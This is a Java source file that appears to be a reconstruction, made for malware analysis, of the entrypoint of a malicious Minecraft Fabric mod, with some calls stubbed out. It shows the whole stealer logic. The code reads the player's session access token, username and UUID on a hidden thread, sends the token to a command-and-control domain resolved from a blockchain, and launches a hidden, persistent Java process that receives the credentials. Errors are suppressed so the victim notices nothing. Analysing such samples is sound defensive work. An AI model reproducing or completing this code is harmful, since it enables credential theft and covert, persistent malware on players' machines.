// Original: net.fabric.cDjjstjaey (Fabric entrypoint "main")
// Reconstruction for analysis, deliberately non-functional (see Defanged.java).
package silentnet.readable;

import java.io.File;
import java.lang.ProcessBuilder.Redirect;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.Base64;
import net.fabricmc.api.ModInitializer;

/** Called automatically by Fabric when Minecraft starts. */
public class ModEntry implements ModInitializer {

    @Override
    public void onInitialize() {
        // Separate thread, so Minecraft keeps loading normally and nothing looks odd.
        new Thread(() -> {
            try {
                // 1. Read the credentials from the running game.
                String accessToken = SessionStealer.readAccessToken();
                String username = SessionStealer.readUsername();
                String uuid = SessionStealer.readUuid();
                if (uuid == null) uuid = "unknown";

                // 2. Get the C2 domain from the blockchain and send the token right away.
                Loader loader = new Loader();
                String domain = loader.resolveC2Domain();
                String prefireId = loader.sendTokenImmediately(domain, accessToken, Loader.CUSTOMER_ID);

                // 3. Pack everything for the second process as Base64 JSON.
                String mcInfo = base64("{\"username\":\"" + Json.escape(username)
                        + "\",\"uuid\":\"" + Json.escape(uuid)
                        + "\",\"accessToken\":\"" + Json.escape(accessToken) + "\"}");

                String context = base64("{\"mcInfo\":\"" + mcInfo
                        + "\",\"prefireId\":\"" + (prefireId != null ? prefireId : "null")
                        + "\",\"userId\":\"" + Json.escape(Loader.CUSTOMER_ID)
                        + "\",\"tag\":\"" + Json.escape(Loader.TAG)
                        + "\",\"domain\":\"" + Json.escape(domain)
                        + "\",\"gameDir\":\"" + Json.escape(findGameDir().toString())
                        + "\",\"mcUsername\":\"" + Json.escape(username)
                        + "\",\"mcUuid\":\"" + Json.escape(uuid)
                        + "\",\"env\":\"Fabric\"}");

                // 4. Start the same JAR as a separate, windowless Java process.
                //    It keeps running even after Minecraft is closed.
                Path jar = Path.of(ModEntry.class.getProtectionDomain()
                        .getCodeSource().getLocation().toURI());
                Path dir = Loader.workDir();
                Defanged.createDirectories(dir); // Original: Files.createDirectories(dir)

                ProcessBuilder pb = new ProcessBuilder(
                        findJava().toString(), "-cp", jar.toString(),
                        Loader.class.getName(), context);
                pb.redirectInput(Redirect.from(new File("NUL")));
                pb.redirectOutput(Redirect.appendTo(dir.resolve("_spawn.log").toFile()));
                pb.redirectErrorStream(true);
                pb.directory(dir.toFile());
                Defanged.startProcess(pb); // Original: pb.start()
            } catch (Exception ignored) {
                // Errors are swallowed, the victim sees nothing.
            }
        }).start();
    }

    /** Prefers javaw.exe because it does not open a console window. */
    static Path findJava() {
        String home = System.getProperty("java.home");
        Path javaw = Path.of(home, "bin", "javaw.exe");
        return Files.exists(javaw) ? javaw : Path.of(home, "bin", "java.exe");
    }

    /** Game directory: the current directory, otherwise the usual .minecraft folder. */
    private static Path findGameDir() {
        Path current = Path.of(System.getProperty("user.dir"));
        if (Files.exists(current.resolve("options.txt"))
                || Files.exists(current.resolve("config"))
                || Files.exists(current.resolve("mods"))) {
            return current;
        }
        String appdata = System.getenv("APPDATA");
        if (appdata != null && Files.exists(Path.of(appdata, ".minecraft"))) {
            return Path.of(appdata, ".minecraft");
        }
        Path home = Path.of(System.getProperty("user.home"), ".minecraft");
        return Files.exists(home) ? home : current;
    }

    private static String base64(String text) {
        return Base64.getEncoder().encodeToString(text.getBytes(StandardCharsets.UTF_8));
    }
}
